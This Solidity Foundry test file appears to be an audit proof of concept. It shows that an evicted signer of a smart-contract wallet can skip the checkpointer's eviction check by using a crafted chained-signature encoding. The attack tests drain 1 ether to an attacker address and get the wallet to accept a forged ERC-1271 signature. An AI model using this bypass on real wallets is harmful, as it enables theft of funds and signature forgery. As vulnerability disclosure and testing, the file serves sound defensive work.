// SPDX-License-Identifier: Apache-2.0
pragma solidity ^0.8.27;

import { Test } from "forge-std/Test.sol";

import { Factory } from "../../src/Factory.sol";
import { Stage1Module } from "../../src/Stage1Module.sol";
import { Payload } from "../../src/modules/Payload.sol";
import { BaseSig } from "../../src/modules/auth/BaseSig.sol";
import { ICheckpointer, Snapshot } from "../../src/modules/interfaces/ICheckpointer.sol";

/// @notice Honest checkpointer middleware: the (trusted) operator publishes, per wallet, the latest
///         configuration known from the off-chain state channel. Any config whose image hash differs
///         and whose checkpoint is <= snapshot.checkpoint is meant to be considered evicted.
contract SimpleCheckpointer is ICheckpointer {

  address public immutable operator;
  mapping(address => Snapshot) internal snapshots;
  uint256 public calls; // not updated in view; kept for clarity

  constructor() {
    operator = msg.sender;
  }

  function setSnapshot(address _wallet, bytes32 _imageHash, uint256 _checkpoint) external {
    require(msg.sender == operator, "only operator");
    snapshots[_wallet] = Snapshot({ imageHash: _imageHash, checkpoint: _checkpoint });
  }

  function snapshotFor(address _wallet, bytes calldata) external view returns (Snapshot memory) {
    return snapshots[_wallet];
  }

}

contract GBL_H1_Test is Test {

  Factory factory;
  Stage1Module stage1;
  SimpleCheckpointer checkpointer;

  uint256 oldPk = 0xA11CE;
  uint256 newPk = 0xB0B;
  address oldSigner;
  address newSigner;
  address attacker = address(0xBAD);

  uint8 constant THRESHOLD = 1;
  uint8 constant WEIGHT = 1;
  uint8 constant CHECKPOINT_A = 1; // old config
  uint8 constant CHECKPOINT_B = 5; // new config (evicts A)

  bytes32 imageA;
  bytes32 imageB;
  address payable wallet;

  function _imageHash(address _signer, uint256 _checkpoint, address _checkpointer) internal pure returns (bytes32 h) {
    bytes32 leaf = keccak256(abi.encodePacked("Sequence signer:\n", _signer, uint256(WEIGHT)));
    h = keccak256(abi.encode(leaf, bytes32(uint256(THRESHOLD))));
    h = keccak256(abi.encode(h, bytes32(_checkpoint)));
    h = keccak256(abi.encode(h, bytes32(uint256(uint160(_checkpointer)))));
  }

  function setUp() public {
    factory = new Factory();
    stage1 = new Stage1Module(address(factory), address(0));
    checkpointer = new SimpleCheckpointer();

    oldSigner = vm.addr(oldPk);
    newSigner = vm.addr(newPk);

    imageA = _imageHash(oldSigner, CHECKPOINT_A, address(checkpointer));
    imageB = _imageHash(newSigner, CHECKPOINT_B, address(checkpointer));

    // Wallet deployed counterfactually with config A (stage 1, image A)
    wallet = payable(factory.deploy(address(stage1), imageA));
    vm.deal(wallet, 10 ether);

    // Off-chain: A signed an update to B (old key removed). The checkpointer now reports B @ checkpoint 5,
    // i.e. config A is evicted. The wallet on this chain was never updated on-chain.
    checkpointer.setSnapshot(wallet, imageB, CHECKPOINT_B);
  }

  // ---- payload helpers ----

  function _packedPayload() internal view returns (bytes memory) {
    // globalFlag 0x11: space = 0, nonce size 0 (nonce 0), single call
    // call flags 0x42: explicit `to`, has value, behaviorOnError = revert (1 << 6)
    return abi.encodePacked(uint8(0x11), uint8(0x42), attacker, uint256(1 ether));
  }

  function _decodedPayload() internal view returns (Payload.Decoded memory d) {
    d.kind = Payload.KIND_TRANSACTIONS;
    d.calls = new Payload.Call[](1);
    d.calls[0] = Payload.Call({
      to: attacker,
      value: 1 ether,
      data: "",
      gasLimit: 0,
      delegateCall: false,
      onlyFallback: false,
      behaviorOnError: Payload.BEHAVIOR_REVERT_ON_ERROR
    });
    d.space = 0;
    d.nonce = 0;
  }

  function _signLeaf(uint256 _pk, bytes32 _opHash) internal pure returns (bytes memory) {
    (uint8 v, bytes32 r, bytes32 s) = vm.sign(_pk, _opHash);
    uint256 yParityAndS = uint256(s) | (uint256(v - 27) << 255);
    // FLAG_SIGNATURE_HASH (0x0) with weight 1 in low nibble
    return abi.encodePacked(uint8(0x01), r, bytes32(yParityAndS));
  }

  // Honest top-level encoding: flag 0x44 = checkpointer bit (0x40) | 1-byte checkpoint (0x04)
  // then checkpointer address, uint24 checkpointer data length, data, checkpoint, threshold, tree.
  function _honestSig(bytes memory _leaf) internal view returns (bytes memory) {
    return abi.encodePacked(
      uint8(0x44), address(checkpointer), uint24(0), uint8(CHECKPOINT_A), uint8(THRESHOLD), _leaf
    );
  }

  // Honest chained encoding: top flag 0x41 + checkpointer + data, link does not repeat the checkpointer.
  function _honestChainedSig(bytes memory _leaf) internal view returns (bytes memory) {
    bytes memory link = abi.encodePacked(uint8(0x04), uint8(CHECKPOINT_A), uint8(THRESHOLD), _leaf);
    return abi.encodePacked(uint8(0x41), address(checkpointer), uint24(0), uint24(link.length), link);
  }

  // Attack encoding: top flag 0x01 (chained, NO checkpointer bit). One link whose own flag has 0x40 and
  // names the checkpointer address (no data, since links are recovered with _ignoreCheckpointer = true).
  function _attackSig(bytes memory _leaf) internal view returns (bytes memory) {
    bytes memory link =
      abi.encodePacked(uint8(0x44), address(checkpointer), uint8(CHECKPOINT_A), uint8(THRESHOLD), _leaf);
    return abi.encodePacked(uint8(0x01), uint24(link.length), link);
  }

  // ---- tests ----

  function test_control_honestEncodingRevertsUnusedSnapshot() external {
    bytes32 opHash = Payload.hashFor(_decodedPayload(), wallet);
    bytes memory leaf = _signLeaf(oldPk, opHash);

    vm.expectRevert(
      abi.encodeWithSelector(BaseSig.UnusedSnapshot.selector, Snapshot({ imageHash: imageB, checkpoint: CHECKPOINT_B }))
    );
    Stage1Module(wallet).execute(_packedPayload(), _honestSig(leaf));

    vm.expectRevert(
      abi.encodeWithSelector(BaseSig.UnusedSnapshot.selector, Snapshot({ imageHash: imageB, checkpoint: CHECKPOINT_B }))
    );
    Stage1Module(wallet).execute(_packedPayload(), _honestChainedSig(leaf));

    assertEq(attacker.balance, 0);
    assertEq(wallet.balance, 10 ether);
  }

  function test_attack_skipCheckpointerViaChainedLink() external {
    bytes32 opHash = Payload.hashFor(_decodedPayload(), wallet);
    bytes memory leaf = _signLeaf(oldPk, opHash);

    // Ensure the checkpointer is never consulted on the attack path
    vm.expectCall(address(checkpointer), abi.encodeWithSelector(ICheckpointer.snapshotFor.selector), 0);

    uint256 walletBefore = wallet.balance;
    Stage1Module(wallet).execute(_packedPayload(), _attackSig(leaf));

    assertEq(attacker.balance, 1 ether, "attacker received ETH via evicted config");
    assertEq(wallet.balance, walletBefore - 1 ether);
    assertEq(Stage1Module(wallet).readNonce(0), 1);
  }

  function test_attack_isValidSignatureArbitraryDigest() external {
    bytes32 digest = keccak256("evicted signer signs anything");
    Payload.Decoded memory d = Payload.fromDigest(digest);
    bytes32 opHash = Payload.hashFor(d, wallet);
    bytes memory leaf = _signLeaf(oldPk, opHash);

    // Honest encoding: rejected by the checkpointer snapshot
    vm.expectRevert(
      abi.encodeWithSelector(BaseSig.UnusedSnapshot.selector, Snapshot({ imageHash: imageB, checkpoint: CHECKPOINT_B }))
    );
    Stage1Module(wallet).isValidSignature(digest, _honestSig(leaf));

    // Attack encoding: accepted with the ERC-1271 magic value
    bytes4 res = Stage1Module(wallet).isValidSignature(digest, _attackSig(leaf));
    assertEq(res, bytes4(0x1626ba7e));
  }

}
